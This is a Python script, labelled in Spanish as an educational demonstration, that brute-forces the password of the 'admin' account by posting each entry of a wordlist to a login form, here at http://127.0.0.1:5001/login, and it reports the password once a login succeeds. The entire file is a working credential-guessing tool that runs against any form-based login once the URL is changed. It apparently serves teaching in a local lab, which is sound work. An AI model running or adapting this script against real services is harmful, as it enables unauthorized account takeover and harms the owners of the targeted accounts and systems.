import urllib.request
import urllib.parse
import urllib.error
import time

url = "http://127.0.0.1:5001/login"
user = "admin"

def try_password(p):
    data = urllib.parse.urlencode({"username": user, "password": p}).encode()
    req = urllib.request.Request(url, data=data)
    try:
        with urllib.request.urlopen(req, timeout=3) as resp:
            if resp.getcode() == 200:
                return True
            return False
    except urllib.error.HTTPError as e:
        if e.code == 401:
            return False
        return False
    except Exception:
        return False

def run(wordlist_path="passwords.txt", delay=0.05):
    print("=" * 60)
    print("ATAQUE DE FUERZA BRUTA - DEMOSTRACIÓN EDUCATIVA")
    print("=" * 60)
    print(f"Target: {url}")
    print(f"Usuario: {user}")
    print(f"Wordlist: {wordlist_path}")
    print("=" * 60)
    print()
    
    intentos = 0
    start_time = time.time()
    
    with open(wordlist_path, "r", encoding="utf-8") as f:
        for line in f:
            pwd = line.strip()
            if not pwd:
                continue
            
            intentos += 1
            ok = try_password(pwd)
            
            if ok:
                elapsed = time.time() - start_time
                print(f"\n{'=' * 60}")
                print(f"✓ ¡CONTRASEÑA ENCONTRADA!")
                print(f"{'=' * 60}")
                print(f"Usuario: {user}")
                print(f"Contraseña: {pwd}")
                print(f"Intentos: {intentos}")
                print(f"Tiempo: {elapsed:.2f} segundos")
                print(f"{'=' * 60}")
                return pwd
            else:
                print(f"[{intentos}] Probando: {pwd:<20} ✗ FALLIDO")
            
            time.sleep(delay)
    
    print(f"\n✗ No se encontró la contraseña después de {intentos} intentos")

if __name__ == "__main__":
    run()
